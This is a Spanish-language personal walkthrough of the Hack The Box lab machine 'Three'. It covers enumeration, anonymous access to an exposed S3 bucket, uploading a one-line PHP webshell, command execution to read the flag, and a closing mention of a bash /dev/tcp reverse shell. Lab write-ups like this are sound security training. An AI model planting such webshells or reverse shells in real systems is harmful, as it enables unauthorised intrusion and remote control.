# HTB - Máquina Three (Notas Personales)

## 1. Reconocimiento inicial
- Teníamos solo la IP del target (`$TARGET_IP`).
- Escaneo web directo:
  ```bash
  curl http://$TARGET_IP
  ```
  → Título: **The Toppers** → pista del dominio `thetoppers.htb`.

## 2. Configuración de /etc/hosts
Añadir dominio manualmente:
```bash
echo "$TARGET_IP thetoppers.htb" | sudo tee -a /etc/hosts
```

## 3. Descubrimiento de Virtual Hosts
- Intentamos fuzzing de vHosts con `ffuf` y varias wordlists.
- Apareció página “Congratulations, site created successfully!” → vHost por defecto.

## 4. Detectado bucket de Amazon S3
- Descubrimos que `s3.thetoppers.htb` expone un bucket S3.
- Comando para listar anónimamente:
  ```bash
  aws s3 ls s3://thetoppers.htb --no-sign-request --endpoint-url http://s3.thetoppers.htb
  ```

### Archivos encontrados:
- `index.php`
- `.htaccess`
- Directorio `images/`

## 5. Subida de WebShell
Creamos un webshell simple:
```php
<?php system($_GET['cmd']); ?>
```

Subida al bucket:
```bash
aws s3 cp shell.php s3://thetoppers.htb/shell.php --no-sign-request --endpoint-url http://s3.thetoppers.htb
```

## 6. Ejecución remota de comandos (RCE)
Acceso vía navegador:
```
http://thetoppers.htb/shell.php?cmd=whoami
http://thetoppers.htb/shell.php?cmd=ls+../
```

### Encontrada la flag:
- Vimos `flag.txt` en el directorio.
- Lectura del contenido:
```bash
curl "http://thetoppers.htb/shell.php?cmd=cat+../flag.txt"
```

## 7. Notas
- Se podría mejorar con una reverse shell (`bash -i >& /dev/tcp/...`).
- Claves para recordar:
  - Siempre revisar certificados SSL y cabeceras HTTP.
  - Revisar CNAMEs/DNS → buckets S3.
  - Usar `--no-sign-request` para acceso anónimo en S3.
  - No olvidar probar subdominios clásicos (`www`, `dev`, etc.).
